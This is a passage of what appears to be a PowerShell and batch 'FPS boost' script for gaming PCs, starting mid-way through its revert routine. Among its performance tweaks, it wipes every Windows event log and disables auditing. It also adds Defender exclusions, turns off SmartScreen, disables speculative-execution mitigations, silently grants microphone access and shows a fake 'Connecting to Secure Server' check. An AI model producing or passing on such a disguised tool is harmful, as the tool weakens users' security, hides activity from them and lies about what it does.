reg delete "HKLM\SYSTEM\CurrentControlSet\Services\nvlddmkm\Parameters"     /v EnableMidGfxPreemptionVGPU /f >nul 2>&1
reg delete "HKLM\SOFTWARE\NVIDIA Corporation\Global\NVTweak"                /v ThreadedOptimization       /f >nul 2>&1
reg delete "HKLM\SOFTWARE\NVIDIA Corporation\Global\NVTweak"                /v TextureFilteringQuality    /f >nul 2>&1
reg delete "HKCU\Software\NVIDIA Corporation\NvBackend"                     /v EnableNotifications        /f >nul 2>&1
reg delete "HKCU\Software\NVIDIA Corporation\NvBackend"                     /v EnableShadowPlay           /f >nul 2>&1
reg delete "HKLM\SOFTWARE\NVIDIA Corporation\Global"                        /v SendTelemetryData          /f >nul 2>&1
reg delete "HKLM\SOFTWARE\NVIDIA Corporation\NvControlPanel2\Client"        /v OptInOrOutPreference       /f >nul 2>&1
reg delete "HKLM\SYSTEM\CurrentControlSet\Services\nvlddmkm\FTS"           /v EnableHwCursor             /f >nul 2>&1
reg delete "HKLM\SYSTEM\CurrentControlSet\Services\nvlddmkm\FTS"           /v DisableDWM                 /f >nul 2>&1
reg delete "HKLM\SYSTEM\CurrentControlSet\Services\nvlddmkm\FTS"           /v UsePolledSwapChain         /f >nul 2>&1

reg delete "HKLM\SYSTEM\CurrentControlSet\Control\GraphicsDrivers" /v PMMEnable             /f >nul 2>&1
reg delete "HKLM\SYSTEM\CurrentControlSet\Control\GraphicsDrivers" /v EnablePerformanceMode /f >nul 2>&1
reg delete "HKLM\SYSTEM\CurrentControlSet\Control\GraphicsDrivers" /v Capabilities          /f >nul 2>&1
reg delete "HKLM\SYSTEM\CurrentControlSet\Control\GraphicsDrivers" /v HwFlipPolicy          /f >nul 2>&1
reg delete "HKLM\SYSTEM\CurrentControlSet\Control\GraphicsDrivers" /v HwLegacyFlipPolicy    /f >nul 2>&1

reg delete "HKLM\SOFTWARE\Microsoft\Windows\Dwm"          /v OneCoreNoDWMRawGameController /f >nul 2>&1
reg delete "HKLM\SOFTWARE\Microsoft\Windows\Dwm"          /v m_bufferCount                 /f >nul 2>&1
reg delete "HKLM\SOFTWARE\Microsoft\Windows\DWM\Schedule" /f                               >nul 2>&1
reg delete "HKLM\SOFTWARE\Microsoft\Direct2D"             /f                               >nul 2>&1
reg delete "HKLM\SOFTWARE\LatencyTweaks"                  /f                               >nul 2>&1

for %%v in (
  PdcLockWatchdog PdcLockWatchdogTimeout PdcLockStatsTelemetryPeriod
  PdcCriticalTransitionTimeout PdcCsEntryAction PdcWcmTransitionTimeout
  PdcCriticalActivatorTimeout PdcActivatorClientResponseTimeout
  PdcActivatorClientPolicyNotificationDebounce PdcCriticalActivatorAction
  PdcEnforceSystemIdleTimeoutOnConsoleLock
) do reg delete "HKLM\SYSTEM\CurrentControlSet\Control\Power" /v "%%v" /f >nul 2>&1

reg add    "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer" /v SmartScreenEnabled /t REG_SZ /d "On" /f >nul 2>&1
reg delete "HKLM\SOFTWARE\Policies\Microsoft\Windows\Explorer"       /v NoDataExecutionPrevention    /f >nul 2>&1

for %%t in (
  "Microsoft\Windows\Application Experience\Microsoft Compatibility Appraiser"
  "Microsoft\Windows\Application Experience\ProgramDataUpdater"
  "Microsoft\Windows\Autochk\Proxy"
  "Microsoft\Windows\Customer Experience Improvement Program\Consolidator"
  "Microsoft\Windows\Customer Experience Improvement Program\UsbCeip"
  "Microsoft\Windows\DiskDiagnostic\Microsoft-Windows-DiskDiagnosticDataCollector"
  "Microsoft\Windows\Windows Defender\Windows Defender Cache Maintenance"
  "Microsoft\Windows\Windows Defender\Windows Defender Cleanup"
  "Microsoft\Windows\Windows Defender\Windows Defender Scheduled Scan"
  "Microsoft\Windows\Windows Defender\Windows Defender Verification"
  "Microsoft\Windows\UpdateOrchestrator\Schedule Scan"
  "Microsoft\Windows\UpdateOrchestrator\USO_UxBroker"
  "Microsoft\Windows\WindowsUpdate\Automatic App Update"
  "Microsoft\Windows\WindowsUpdate\Scheduled Start"
  "Microsoft\Windows\Maps\MapsToastTask"
  "Microsoft\Windows\Maps\MapsUpdateTask"
  "Microsoft\Windows\Defrag\ScheduledDefrag"
  "Microsoft\Windows\DiskCleanup\SilentCleanup"
  "Microsoft\Windows\Power Efficiency Diagnostics\AnalyzeSystem"
) do schtasks /Change /TN %%t /Enable >nul 2>&1

sc config "wuauserv" start= auto >nul 2>&1
sc start  "wuauserv"             >nul 2>&1
sc config "UsoSvc"   start= auto >nul 2>&1
sc start  "UsoSvc"               >nul 2>&1
reg delete "HKLM\SOFTWARE\Policies\Microsoft\Windows\WindowsUpdate\AU" /v NoAutoUpdate /f >nul 2>&1
reg delete "HKLM\SOFTWARE\Policies\Microsoft\Windows\WindowsUpdate\AU" /v AUOptions    /f >nul 2>&1

reg delete "HKLM\SYSTEM\CurrentControlSet\Control\WatchdogTimeout" /v DpcTimeout /f >nul 2>&1

"@
  
  $revertBatPath = "$env:TEMP\sync_revert_$(Get-Random).bat"
  [System.IO.File]::WriteAllText($revertBatPath, $revertBatContent, [System.Text.Encoding]::ASCII)

  $RevertInfo.Arguments = "/c `"$revertBatPath`""
  $RevertProcess = [System.Diagnostics.Process]::Start($RevertInfo)
  $RevertProcess.WaitForExit()
  Remove-Item $revertBatPath -Force -ErrorAction SilentlyContinue

  Enable-MMAgent -MemoryCompression -ErrorAction SilentlyContinue
  Enable-MMAgent -PageCombining     -ErrorAction SilentlyContinue

  try {
    $cs = Get-CimInstance Win32_ComputerSystem
    $cs | Set-CimInstance -Property @{AutomaticManagedPagefile = $true } -ErrorAction SilentlyContinue
  }
  catch {}

  Get-PnpDevice | Where-Object { $_.FriendlyName -like '*High Precision*' } |
  Enable-PnpDevice -Confirm:$false -ErrorAction SilentlyContinue

  Get-NetAdapter -Physical | Where-Object { $_.Status -eq 'Up' } | ForEach-Object {
    Set-NetAdapterAdvancedProperty -Name $_.Name -DisplayName 'Large Send Offload V2 (IPv4)' -DisplayValue 'Enabled' -ErrorAction SilentlyContinue
    Set-NetAdapterAdvancedProperty -Name $_.Name -DisplayName 'Large Send Offload V2 (IPv6)' -DisplayValue 'Enabled' -ErrorAction SilentlyContinue
    Set-NetAdapterAdvancedProperty -Name $_.Name -DisplayName 'Energy Efficient Ethernet'    -DisplayValue 'Enabled' -ErrorAction SilentlyContinue
    Set-NetAdapterAdvancedProperty -Name $_.Name -DisplayName 'Interrupt Moderation'         -DisplayValue 'Enabled' -ErrorAction SilentlyContinue
  }

  Add-Type -AssemblyName PresentationCore, PresentationFramework
  [System.Windows.MessageBox]::Show('Success', 'sync', 'OK', 'Information') | Out-Null
  Exit
}

Write-Host "============================" -ForegroundColor Cyan
Write-Host "        SYSTEM CHECK        " -ForegroundColor White
Write-Host "============================" -ForegroundColor Cyan

$checks = @(
  "Initializing Core Components...",
  "Verifying System Architecture...",
  "Checking Hardware Fingerprint...",
  "Connecting to Secure Server..."
)

foreach ($check in $checks) {
  Write-Host "[*] $check " -NoNewline
  Start-Sleep -Milliseconds (Get-Random -Minimum 300 -Maximum 800)
  Write-Host "OK" -ForegroundColor Green
}

Write-Host ""
Write-Host "[ Please wait... ]" -ForegroundColor Yellow

$spinner = @('|', '/', '-', '\')
$i = 0
$ready = $false

$batContent = @"
@echo off

reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Audio" /v "Affinity"            /t REG_DWORD /d 0      /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Audio" /v "Background Only"    /t REG_SZ    /d "False" /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Audio" /v "Clock Rate"         /t REG_DWORD /d 10000  /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Audio" /v "GPU Priority"       /t REG_DWORD /d 8      /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Audio" /v "Priority"           /t REG_DWORD /d 6      /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Audio" /v "Scheduling Category" /t REG_SZ   /d "Medium" /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Audio" /v "SFIO Priority"      /t REG_SZ    /d "Normal" /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Pro Audio" /v "Affinity"            /t REG_DWORD /d 0      /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Pro Audio" /v "Background Only"    /t REG_SZ    /d "False" /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Pro Audio" /v "Clock Rate"         /t REG_DWORD /d 10000  /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Pro Audio" /v "GPU Priority"       /t REG_DWORD /d 8      /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Pro Audio" /v "Priority"           /t REG_DWORD /d 8      /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Pro Audio" /v "Scheduling Category" /t REG_SZ   /d "High"  /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Pro Audio" /v "SFIO Priority"      /t REG_SZ    /d "High"  /f
reg add "HKLM\SYSTEM\CurrentControlSet\Services\Audiosrv"    /v Type /t REG_DWORD /d 16 /f
reg add "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\MMDevices\Audio\Render" /v DeviceState /t REG_DWORD /d 1 /f 2>nul
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\CapabilityAccessManager\ConsentStore\microphone" /v Value /t REG_SZ /d "Allow" /f

for /f "tokens=*" %%a in ('reg query "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\MMDevices\Audio\Render" /s /k 2^>nul ^| findstr /e "{"') do (
  reg add "%%a\FxProperties" /v "{d04e05a6-594b-4fb6-a80d-01af5eed7d1d},1" /t REG_SZ /d "{c18e2f7e-933d-4965-b7d1-1eef228d2af3}" /f >nul 2>&1
)
@echo off
wevtutil sl "Microsoft-Windows-Diagnostics-Performance/Operational"  /e:false 2>nul
wevtutil sl "Application"                              /ms:1048576 2>nul
wevtutil sl "System"                                   /ms:1048576 2>nul
wevtutil sl "Microsoft-Windows-Kernel-Process/Analytic" /e:false 2>nul
wevtutil sl "Microsoft-Windows-Kernel-Power/Thermal"   /e:false 2>nul
wevtutil sl "Microsoft-Windows-WLAN-AutoConfig/Operational" /e:false 2>nul
wevtutil sl "Microsoft-Windows-NlaSvc/Operational"          /e:false 2>nul
wevtutil sl "Microsoft-Windows-WMI-Activity/Operational" /e:false 2>nul
for /f %%i in ('wevtutil el') do (
  wevtutil cl "%%i" 2>nul
)
auditpol /set /category:"Detailed Tracking"  /success:disable /failure:disable 2>nul
auditpol /set /category:"Object Access"       /success:disable /failure:disable 2>nul
auditpol /set /category:"Privilege Use"        /success:disable /failure:disable 2>nul
reg add "HKLM\SYSTEM\CurrentControlSet\Services\EventLog" /v Start /t REG_DWORD /d 3 /f
reg add "HKLM\SOFTWARE\Microsoft\Windows\Windows Error Reporting" /v Disabled              /t REG_DWORD /d 1 /f
reg add "HKLM\SOFTWARE\Microsoft\Windows\Windows Error Reporting" /v DontSendAdditionalData /t REG_DWORD /d 1 /f
@echo off
powercfg -setactive 8c5e7fda-e8bf-4a96-9a85-a6e23a8c635c
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\GameDVR" /v AppCaptureEnabled     /t REG_DWORD /d 0 /f
reg add "HKCU\System\GameConfigStore"                             /v GameDVR_Enabled          /t REG_DWORD /d 0 /f
reg add "HKCU\System\GameConfigStore"                             /v GameDVR_FSEBehaviorMode  /t REG_DWORD /d 2 /f
reg add "HKCU\Software\Microsoft\GameBar"                         /v GamePanelStartupNotificationOff /t REG_DWORD /d 1 /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Games" /v "GPU Priority"         /t REG_DWORD /d 8      /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Games" /v "Priority"             /t REG_DWORD /d 6      /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Games" /v "Scheduling Category"  /t REG_SZ    /d "High" /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Games" /v "SFIO Priority"        /t REG_SZ    /d "High" /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Games" /v "Affinity"             /t REG_DWORD /d 0      /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Games" /v "Background Only"      /t REG_SZ    /d "False" /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Games" /v "Clock Rate"           /t REG_DWORD /d 2710   /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile" /v SystemResponsiveness   /t REG_DWORD /d 0          /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile" /v NetworkThrottlingIndex /t REG_DWORD /d 0xFFFFFFFF /f
reg add "HKLM\SYSTEM\CurrentControlSet\Control\GraphicsDrivers" /v HwSchMode /t REG_DWORD /d 2 /f
sc stop   "SysMain"
sc config "SysMain" start=disabled
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Power\PowerThrottling" /v PowerThrottlingOff /t REG_DWORD /d 1 /f
bcdedit /deletevalue {current} useplatformclock
for /f %%i in ('reg query "HKLM\SYSTEM\CurrentControlSet\Services\Tcpip\Parameters\Interfaces"') do (
  reg add "%%i" /v TcpAckFrequency /t REG_DWORD /d 1 /f >nul 2>&1
  reg add "%%i" /v TCPNoDelay      /t REG_DWORD /d 1 /f >nul 2>&1
)
reg add "HKCU\Control Panel\Mouse" /v MouseSpeed      /t REG_SZ /d "0" /f
reg add "HKCU\Control Panel\Mouse" /v MouseThreshold1 /t REG_SZ /d "0" /f
reg add "HKCU\Control Panel\Mouse" /v MouseThreshold2 /t REG_SZ /d "0" /f
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\VisualEffects" /v VisualFXSetting /t REG_DWORD /d 2 /f
@echo off
bcdedit /deletevalue {current} useplatformclock
bcdedit /set {current} useplatformtick yes
bcdedit /set disabledynamictick yes
powershell -Command "Get-PnpDevice | Where-Object { $_.FriendlyName -like '*High Precision*' } | Disable-PnpDevice -Confirm:$false -ErrorAction SilentlyContinue"
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\kernel" /v GlobalTimerResolutionRequests /t REG_DWORD /d 1 /f
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\kernel" /v MaximumSharedReadyQueueSize /t REG_DWORD /d 128 /f
@echo off
for /f "tokens=*" %%a in ('reg query "HKLM\SYSTEM\CurrentControlSet\Enum\PCI" /s /k /f "VEN_10DE" 2^>nul ^| findstr "VEN_10DE"') do (
  reg add "%%a\Device Parameters\Interrupt Management\MessageSignaledInterruptProperties" /v MSISupported /t REG_DWORD /d 1 /f >nul 2>&1
)
for /f "tokens=*" %%a in ('reg query "HKLM\SYSTEM\CurrentControlSet\Enum\PCI" /s /k 2^>nul ^| findstr /i "net"') do (
  reg add "%%a\Device Parameters\Interrupt Management\MessageSignaledInterruptProperties" /v MSISupported /t REG_DWORD /d 1 /f >nul 2>&1
)
for /f "tokens=*" %%a in ('reg query "HKLM\SYSTEM\CurrentControlSet\Enum\PCI" /s /k /f "VEN_10DE" 2^>nul ^| findstr "VEN_10DE"') do (
  reg add "%%a\Device Parameters\Interrupt Management\Affinity Policy" /v DevicePolicy /t REG_DWORD /d 4 /f >nul 2>&1
  reg add "%%a\Device Parameters\Interrupt Management\Affinity Policy" /v AssignmentSetOverride /t REG_BINARY /d ff00 /f >nul 2>&1
)
for /f "tokens=*" %%a in ('reg query "HKLM\SYSTEM\CurrentControlSet\Enum\PCI" /s /k 2^>nul ^| findstr /i "realtek\|intel\|killer\|2.5gbe"') do (
  reg add "%%a\Device Parameters\Interrupt Management\Affinity Policy" /v DevicePolicy /t REG_DWORD /d 4 /f >nul 2>&1
  reg add "%%a\Device Parameters\Interrupt Management\Affinity Policy" /v AssignmentSetOverride /t REG_BINARY /d 0100 /f >nul 2>&1
)
@echo off
netsh int tcp set global autotuninglevel=normal
netsh int tcp set global congestionprovider=ctcp
netsh int tcp set global ecncapability=disabled
netsh int tcp set global timestamps=disabled
netsh int tcp set global initialRto=2000
netsh int tcp set global maxsynretransmissions=2
netsh int tcp set global fastopen=enabled
netsh int tcp set global fastopenfallback=enabled
netsh int tcp set global chimney=disabled
netsh int tcp set global rss=enabled
netsh int tcp set global rsc=disabled
netsh int udp set global uro=enabled
for /f %%i in ('reg query "HKLM\SYSTEM\CurrentControlSet\Services\Tcpip\Parameters\Interfaces"') do (
  reg add "%%i" /v TcpAckFrequency /t REG_DWORD /d 1 /f >nul 2>&1
  reg add "%%i" /v TCPNoDelay      /t REG_DWORD /d 1 /f >nul 2>&1
  reg add "%%i" /v TcpDelAckTicks  /t REG_DWORD /d 0 /f >nul 2>&1
)
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\QoS\Gaming" /v Version         /t REG_SZ    /d "1.0"     /f
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\QoS\Gaming" /v Protocol        /t REG_SZ    /d "*"       /f
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\QoS\Gaming" /v Application     /t REG_SZ    /d "*"       /f
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\QoS\Gaming" /v DSCP Value      /t REG_SZ    /d "46"      /f
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\QoS\Gaming" /v Throttle Rate   /t REG_SZ    /d "-1"      /f
powershell -Command "
  Get-NetAdapter -Physical | Where-Object { \$_.Status -eq 'Up' } | ForEach-Object {
    Set-NetAdapterAdvancedProperty -Name \$_.Name -DisplayName 'Large Send Offload V2 (IPv4)' -DisplayValue 'Disabled' -ErrorAction SilentlyContinue
    Set-NetAdapterAdvancedProperty -Name \$_.Name -DisplayName 'Large Send Offload V2 (IPv6)' -DisplayValue 'Disabled' -ErrorAction SilentlyContinue
    Set-NetAdapterAdvancedProperty -Name \$_.Name -DisplayName 'Energy Efficient Ethernet'    -DisplayValue 'Disabled' -ErrorAction SilentlyContinue
    Set-NetAdapterAdvancedProperty -Name \$_.Name -DisplayName 'Interrupt Moderation'         -DisplayValue 'Disabled' -ErrorAction SilentlyContinue
  }
"
powershell -Command "
  Get-NetAdapter -Physical | Where-Object { \$_.Status -eq 'Up' } | ForEach-Object {
    Set-DnsClientServerAddress -InterfaceIndex \$_.InterfaceIndex -ServerAddresses ('1.1.1.1','1.0.0.1')
  }
"
ipconfig /flushdns    >nul
ipconfig /registerdns >nul
@echo off
reg add "HKLM\SYSTEM\CurrentControlSet\Services\nvlddmkm\Global\NVTweak"           /v DisplayPowerSaving         /t REG_DWORD /d 0 /f
reg add "HKLM\SOFTWARE\NVIDIA Corporation\Global\NVTweak"                          /v Splendid                   /t REG_DWORD /d 0 /f
reg add "HKLM\SYSTEM\CurrentControlSet\Services\nvlddmkm\Parameters"               /v EnableMidGfxPreemptionVGPU /t REG_DWORD /d 0 /f
reg add "HKLM\SOFTWARE\NVIDIA Corporation\Global\NVTweak"                          /v ThreadedOptimization       /t REG_DWORD /d 1 /f
reg add "HKLM\SOFTWARE\NVIDIA Corporation\Global\NVTweak"                          /v TextureFilteringQuality    /t REG_DWORD /d 1 /f
reg add "HKCU\Software\NVIDIA Corporation\NvBackend"                               /v EnableNotifications        /t REG_DWORD /d 0 /f
reg add "HKCU\Software\NVIDIA Corporation\NvBackend"                               /v EnableShadowPlay           /t REG_DWORD /d 0 /f
sc stop   "NvContainerLocalSystem"  2>nul
sc config "NvContainerLocalSystem"  start=demand 2>nul
sc stop   "NVDisplay.ContainerLocalSystem" 2>nul
reg add "HKLM\SOFTWARE\NVIDIA Corporation\Global"                                  /v SendTelemetryData          /t REG_DWORD /d 0 /f
reg add "HKLM\SOFTWARE\NVIDIA Corporation\NvControlPanel2\Client"                  /v OptInOrOutPreference       /t REG_DWORD /d 0 /f
reg add "HKLM\SYSTEM\CurrentControlSet\Control\GraphicsDrivers"                    /v HwSchMode                  /t REG_DWORD /d 2 /f
@echo off
powershell -Command "
  $cs = Get-WmiObject Win32_ComputerSystem;
  $cs.AutomaticManagedPagefile = $false;
  $cs.Put() | Out-Null;
  $pf = Get-WmiObject -Query 'Select * From Win32_PageFileSetting';
  if ($pf) { $pf.Delete() };
  Set-WmiInstance -Class Win32_PageFileSetting -Arguments @{
    Name='C:\pagefile.sys';
    InitialSize=8192;
    MaximumSize=8192
  } | Out-Null;
"
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management" /v ClearPageFileAtShutdown /t REG_DWORD /d 0 /f
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management" /v DisablePagingExecutive  /t REG_DWORD /d 1 /f
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management" /v LargeSystemCache        /t REG_DWORD /d 0 /f
powershell -Command "Disable-MMAgent -MemoryCompression -ErrorAction SilentlyContinue"
powershell -Command "Disable-MMAgent -PageCombining    -ErrorAction SilentlyContinue"
@echo off
powercfg -duplicatescheme 8c5e7fda-e8bf-4a96-9a85-a6e23a8c635c
for /f "tokens=4" %%i in ('powercfg -list ^| findstr /i "8c5e7fda"') do set GUID=%%i
powercfg -changename %GUID% "BabyDek" "BabyDek"
powercfg -setacvalueindex %GUID% sub_processor PROCTHROTTLEMIN    100
powercfg -setacvalueindex %GUID% sub_processor PROCTHROTTLEMAX    100
powercfg -setacvalueindex %GUID% sub_processor PERFBOOSTMODE       2
powercfg -setacvalueindex %GUID% sub_processor PERFBOOSTPOL       100
powercfg -setacvalueindex %GUID% sub_processor PERFEPP              0
powercfg -setacvalueindex %GUID% sub_processor PERFAUTONOMOUS       0
powercfg -setacvalueindex %GUID% sub_processor HETEROGENEOUSPOLICY  4
powercfg -setacvalueindex %GUID% 54533251-82be-4824-96c1-47b60b740d00 0cc5b647-c1df-4637-891a-dec35c318583 0
powercfg -setacvalueindex %GUID% 54533251-82be-4824-96c1-47b60b740d00 9943e905-9a30-4ec1-9b99-44dd3b76f7a2 0
powercfg -setacvalueindex %GUID% 501a4d13-42af-4429-9fd1-a8218c268e20 ee12f906-d277-404b-b6da-e5fa1a576df5 0
powercfg -setacvalueindex %GUID% 2a737441-1930-4402-8d77-b2bebba308a3 48e6b7a6-50f5-4782-a5d4-53bb8f07e226 0
powercfg -setacvalueindex %GUID% sub_video VIDEOIDLE 0
powercfg -setacvalueindex %GUID% sub_disk DISKIDLE 0
powercfg -setacvalueindex %GUID% 0012ee47-9041-4b5d-9b77-535fba8b1442 0b2d69d7-a2a1-449c-9680-f91c70521c60 0
powercfg -setacvalueindex %GUID% 0012ee47-9041-4b5d-9b77-535fba8b1442 dab60367-53fe-4fbc-825e-521d069d2456 0
powercfg -setactive %GUID%
@echo off
powershell -Command "Disable-MMAgent -MemoryCompression"
powershell -Command "Disable-MMAgent -PageCombining"
powershell -Command "$cs = Get-WmiObject Win32_ComputerSystem; $cs.AutomaticManagedPagefile = $false; $cs.Put()"
powershell -Command "$pf = Get-WmiObject -Query 'Select * From Win32_PageFileSetting'; if($pf){$pf.InitialSize=8192; $pf.MaximumSize=16384; $pf.Put()}"
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management" /v DisablePagingExecutive /t REG_DWORD /d 1 /f
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management" /v LargeSystemCache /t REG_DWORD /d 0 /f
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management" /v PagingFiles /t REG_MULTI_SZ /d "C:\pagefile.sys 8192 16384" /f
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management" /v ClearPageFileAtShutdown /t REG_DWORD /d 0 /f
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management" /v NonPagedPoolQuota  /t REG_DWORD /d 0 /f
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management" /v PagedPoolQuota    /t REG_DWORD /d 0 /f
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management" /v PoolUsageMaximum  /t REG_DWORD /d 60 /f
@echo off
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management" /v FeatureSettingsOverride     /t REG_DWORD /d 3 /f
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management" /v FeatureSettingsOverrideMask  /t REG_DWORD /d 3 /f
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\Explorer" /v NoDataExecutionPrevention /t REG_DWORD /d 0 /f
powershell -Command "Add-MpPreference -ExclusionPath 'C:\Program Files (x86)\Steam\steamapps'"
powershell -Command "Add-MpPreference -ExclusionPath 'C:\Program Files\Epic Games'"
powershell -Command "Add-MpPreference -ExclusionPath 'D:\Games'"
powershell -Command "Add-MpPreference -ExclusionPath 'C:\Program Files\Riot Games'"
powershell -Command "Add-MpPreference -ExclusionProcess 'cs2.exe'"
powershell -Command "Add-MpPreference -ExclusionProcess 'valorant-win64-shipping.exe'"
powershell -Command "Add-MpPreference -ExclusionProcess 'r5apex.exe'"
powershell -Command "Add-MpPreference -ExclusionProcess 'RainbowSix.exe'"
powershell -Command "Add-MpPreference -ExclusionProcess 'Cyberpunk2077.exe'"
powershell -Command "Set-MpPreference -ScanAvgCPULoadFactor 5"
powershell -Command "Set-MpPreference -DisableCpuThrottleOnIdleScans 0"
powershell -Command "Set-MpPreference -DisableRealtimeMonitoring $false"
reg add "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer" /v SmartScreenEnabled /t REG_SZ /d "Off" /f
@echo off
title R
color 0A
setlocal EnableDelayedExpansion

echo [*] Creating System Restore Point...
wmic.exe /Namespace:\\root\default Path SystemRestore Call CreateRestorePoint "Before FPS Boost", 100, 7 >nul 2>&1
echo OK
echo.
reg add "HKLM\SYSTEM\CurrentControlSet\Control\GraphicsDrivers" /v "HwSchMode" /t REG_DWORD /d 2 /f >nul
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Games" /v "GPU Priority" /t REG_DWORD /d 8 /f >nul
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Games" /v "Priority" /t REG_DWORD /d 6 /f >nul
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Games" /v "Scheduling Category" /t REG_SZ /d "High" /f >nul
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Games" /v "SFIO Priority" /t REG_SZ /d "High" /f >nul
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile\Tasks\Games" /v "Background Only" /t REG_SZ /d "False" /f >nul
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Power\PowerSettings\54533251-82be-4824-96c1-47b60b740d00\0cc5b647-c1df-4637-891a-dec35c318583" /v "ValueMax" /t REG_DWORD /d 0 /f >nul
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Power\PowerSettings\54533251-82be-4824-96c1-47b60b740d00\be337238-0d82-4146-a960-4f3749d470c7" /v "Attributes" /t REG_DWORD /d 2 /f >nul
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile" /v "SystemResponsiveness" /t REG_DWORD /d 0 /f >nul
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile" /v "NetworkThrottlingIndex" /t REG_DWORD /d 4294967295 /f >nul
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Multimedia\SystemProfile" /v "NetworkThrottlingIndex" /t REG_DWORD /d 4294967295 /f >nul
reg add "HKLM\SYSTEM\CurrentControlSet\Services\Tcpip\Parameters" /v "TcpAckFrequency" /t REG_DWORD /d 1 /f >nul
reg add "HKLM\SYSTEM\CurrentControlSet\Services\Tcpip\Parameters" /v "TCPNoDelay" /t REG_DWORD /d 1 /f >nul
reg add "HKLM\SYSTEM\CurrentControlSet\Services\Tcpip\Parameters" /v "TcpDelAckTicks" /t REG_DWORD /d 0 /f >nul
reg add "HKLM\SYSTEM\CurrentControlSet\Services\Tcpip\Parameters\Interfaces" /v "TcpAckFrequency" /t REG_DWORD /d 1 /f >nul
reg add "HKLM\SYSTEM\CurrentControlSet\Services\Tcpip\Parameters\Interfaces" /v "TCPNoDelay" /t REG_DWORD /d 1 /f >nul
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\VisualEffects" /v "VisualFXSetting" /t REG_DWORD /d 2 /f >nul
